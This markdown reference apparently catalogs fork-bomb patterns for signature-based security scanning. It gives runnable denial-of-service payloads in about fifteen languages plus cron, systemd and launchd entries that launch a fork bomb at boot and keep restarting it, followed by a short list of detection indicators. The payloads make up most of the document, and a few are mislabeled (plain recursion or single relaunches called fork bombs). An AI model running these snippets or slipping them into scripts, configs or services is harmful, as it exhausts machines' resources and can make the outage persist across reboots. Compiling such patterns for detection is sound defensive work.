# Forkbomb Pattern Reference for Security Scanning

This document contains known forkbomb patterns organized by system and language for security scanning purposes.

## Unix/Linux Shell (Bash/sh/zsh)

### Classic Bash Forkbomb
```bash
:(){ :|:& };:
```

### Variants
```bash
# Expanded form
forkbomb() { forkbomb | forkbomb & }; forkbomb

# With different function names
bomb() { bomb | bomb & }; bomb
f() { f | f & }; f

# One-liner variants
.(){ .|.& };.
@(){ @|@& };@

# Without function syntax
$0 & $0
```

## Windows

### Batch (.bat/.cmd)
```batch
:loop
start "" %0
goto loop

REM Alternative
%0|%0

REM With call
:a
call :a
goto :a
```

### PowerShell
```powershell
while($true) { Start-Process powershell }

# Recursive function
function bomb { bomb; bomb }; bomb

# Background jobs
while(1){Start-Job {&$MyInvocation.MyCommand.Definition}}
```

### VBScript
```vbscript
Do
CreateObject("Wscript.Shell").Run "wscript.exe " & WScript.ScriptFullName
Loop
```

## Programming Languages

### Python
```python
import os
while True:
    os.fork()

# Alternative
import os; os.system(__file__)

# Recursive
def f(): f(); f()
f()

# Multiprocessing
import multiprocessing as m
def f(): m.Process(target=f).start(); f()
f()
```

### Perl
```perl
fork while 1

# Alternative
perl -e "fork while fork" &
```

### Ruby
```ruby
loop { fork { load __FILE__ } }

# Alternative
fork while true
```

### C/C++
```c
#include <unistd.h>
int main() {
    while(1) fork();
    return 0;
}

// Recursive variant
#include <unistd.h>
int main() {
    fork();
    main();
}
```

### Java
```java
public class ForkBomb {
    public static void main(String[] args) {
        while(true) {
            Runtime.getRuntime().exec(new String[]{"java", "ForkBomb"});
        }
    }
}
```

### JavaScript/Node.js
```javascript
// Node.js using child_process
const { spawn } = require('child_process');
while(true) {
    spawn(process.argv[0], [process.argv[1]]);
}

// Alternative
require('child_process').exec('node ' + __filename);

// Worker threads
const { Worker } = require('worker_threads');
while(true) new Worker(__filename);
```

### PHP
```php
<?php
while(1) {
    pcntl_fork();
}
?>

<?php
exec("php " . __FILE__);
?>
```

### Go
```go
package main
import "os/exec"
func main() {
    for {
        exec.Command("go", "run", "forkbomb.go").Start()
    }
}
```

### Rust
```rust
use std::process::Command;
fn main() {
    loop {
        Command::new("cargo").arg("run").spawn().ok();
    }
}
```

## Database Systems

### SQL (Various)
```sql
-- MySQL/MariaDB stored procedure
DELIMITER $$
CREATE PROCEDURE fork()
BEGIN
    CALL fork();
    CALL fork();
END$$
CALL fork();

-- Recursive CTE (PostgreSQL, SQL Server)
WITH RECURSIVE bomb AS (
    SELECT 1 UNION ALL SELECT 1 FROM bomb, bomb
) SELECT * FROM bomb;
```

## Web/Markup Languages

### HTML/JavaScript (Browser-based)
```html
<script>
while(true) {
    window.open(location.href);
}
</script>

<!-- Alternative -->
<script>
setInterval(() => window.open(''), 0);
</script>
```

## Configuration/Automation

### Cron
```cron
* * * * * /bin/bash -c ":(){ :|:& };:"
```

### Systemd Service
```ini
[Service]
ExecStart=/bin/bash -c ":(){ :|:& };:"
Restart=always
```

## macOS Specific

### AppleScript
```applescript
on run
    do shell script quoted form of POSIX path of (path to me)
    run
end run
```

### launchd plist
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN">
<plist version="1.0">
<dict>
    <key>KeepAlive</key>
    <true/>
    <key>RunAtLoad</key>
    <true/>
    <key>Program</key>
    <string>/bin/bash</string>
    <key>ProgramArguments</key>
    <array>
        <string>-c</string>
        <string>:(){ :|:& };:</string>
    </array>
</dict>
</plist>
```

## Detection Patterns (Regex)

### Key indicators to scan for:
- `fork()` in loops or recursive calls
- Recursive function definitions with self-calls
- `fork while` patterns
- `:()` function syntax in shell
- Process spawning in infinite loops
- `Start-Process` in PowerShell loops
- Recursive CTEs without proper termination
- `window.open()` in JavaScript loops

## Scanning Recommendations

1. **Pattern matching**: Look for combinations of:
   - Loop constructs (while, for, loop, goto)
   - Process creation functions (fork, exec, spawn, Start-Process)
   - Recursive calls without base cases
   - Self-executing scripts

2. **Context analysis**:
   - Check for missing loop termination conditions
   - Verify presence of process limits or throttling
   - Look for recursive functions calling themselves multiple times

3. **File extensions to monitor**:
   - Shell: .sh, .bash, .zsh, .fish
   - Windows: .bat, .cmd, .ps1, .vbs
   - Scripts: .py, .pl, .rb, .js, .php
   - Compiled: .c, .cpp, .go, .rs, .java

## Notes

- All patterns above are for **DEFENSIVE SECURITY PURPOSES ONLY**
- These should be used to create signatures for security scanning tools
- Implement proper logging when patterns are detected
- Consider whitelisting legitimate uses of fork() in production code
- Combine pattern matching with behavioral analysis for best results
